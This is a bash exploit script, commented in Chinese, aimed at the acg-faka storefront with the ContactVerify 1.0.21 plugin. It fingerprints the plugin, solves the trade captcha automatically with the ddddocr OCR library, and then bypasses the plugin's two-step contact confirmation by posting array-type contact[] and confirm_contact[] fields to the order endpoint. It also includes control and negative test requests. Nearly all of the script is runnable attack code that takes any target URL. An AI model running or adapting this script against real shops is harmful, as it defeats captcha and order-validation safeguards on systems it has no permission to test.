#!/usr/bin/env bash
# acg-faka + ContactVerify 1.0.21 —— 数组型 contact 绕过「两次联系方式确认」
# 用法：bash cv_bypass.sh https://TARGET [item_id] [pay_id]
# 依赖：curl、python3 + ddddocr（pip install ddddocr）

T=${1:?target}
ITEM=${2:-10}
PAY=${3:-1}
UA='Mozilla/5.0'
J=cj_$$.txt

# 0) 指纹：插件 Hook 是否在（200/0B 即存在）
curl -sk --noproxy '*' -o /dev/null -w 'hook=%{http_code}/%{size_download}\n' \
  "$T/app/Plugin/ContactVerify/Hook/Main.php"

# 1) 取 trade 一次性验证码（同一会话，码取出即作废）
curl -sk --noproxy '*' -A "$UA" -c "$J" -b "$J" \
  "$T/user/captcha/image?action=trade" -o cap.png
CODE=$(python3 -c "
import ddddocr
print(ddddocr.DdddOcr(show_ad=False).classification(open('cap.png','rb').read()))
")
echo "captcha=$CODE"

# 2) 正向对照：字符串不一致，应被插件拦下
curl -sk --noproxy '*' -A "$UA" -b "$J" -c "$J" \
  -H "Referer: $T/user/commodity/$ITEM" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "item_id=$ITEM&num=1&pay_id=$PAY&card_id=0&coupon=&race=&password=&request_no=ctrl$RANDOM&captcha=$CODE&contact=13800000001&confirm_contact=13900000002" \
  "$T/user/api/order/trade"; echo

# 3) 绕过：数组型入参，两侧都被转成 "Array" → 判定一致
CODE2=$(curl -sk --noproxy '*' -A "$UA" -c "$J" -b "$J" \
  "$T/user/captcha/image?action=trade" -o cap2.png; \
  python3 -c "
import ddddocr
print(ddddocr.DdddOcr(show_ad=False).classification(open('cap2.png','rb').read()))
")
curl -sk --noproxy '*' -A "$UA" -b "$J" -c "$J" \
  -H "Referer: $T/user/commodity/$ITEM" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "item_id=$ITEM&num=1&pay_id=$PAY&card_id=0&coupon=&race=&password=&request_no=byp$RANDOM&captcha=$CODE2&contact[]=a&confirm_contact[]=a" \
  "$T/user/api/order/trade"; echo

# 4) 反证：弱比较 0e / 双空值均不应绕过
curl -sk --noproxy '*' -A "$UA" -b "$J" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "item_id=$ITEM&num=1&pay_id=$PAY&card_id=0&coupon=&race=&password=&request_no=neg$RANDOM&captcha=$CODE2&contact=0e111&confirm_contact=0e222" \
  "$T/user/api/order/trade"; echo

rm -f "$J" cap.png cap2.png